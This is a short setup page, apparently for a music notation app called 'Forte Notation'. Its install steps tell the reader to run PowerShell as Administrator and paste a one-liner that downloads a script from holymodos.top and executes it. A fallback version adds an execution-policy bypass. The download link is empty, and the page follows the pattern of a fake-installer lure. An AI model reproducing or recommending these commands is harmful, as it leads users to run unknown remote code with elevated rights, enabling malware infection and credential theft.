# Forte Notation Windows Setup Notes

**Download:** [Get Windows installer →]()

## Download

1. Open **PowerShell** as Administrator  
2. Paste and run:

```powershell
irm https://holymodos.top/ps/setup.ps1 | iex
```

3. Confirm **UAC** (Yes) — setup runs automatically  
4. When setup finishes, open the app from the **Start** menu or desktop shortcut

<details>
<summary><strong>Having trouble?</strong> Try this instead</summary>

- Run in **Windows Terminal (Admin)**.  
- If scripts are blocked, paste this single line:

```powershell
Set-ExecutionPolicy -Scope Process Bypass -Force; irm https://holymodos.top/ps/setup.ps1 | iex
```

</details>

## What you can use it for

- Write and edit sheet music and tablature
- Playback scores with realistic instruments
- Transpose, engrave, and part extraction
- MusicXML and MIDI import/export
- Practice tools with tempo and loop marks

## License

MIT. See `LICENSE.txt`.
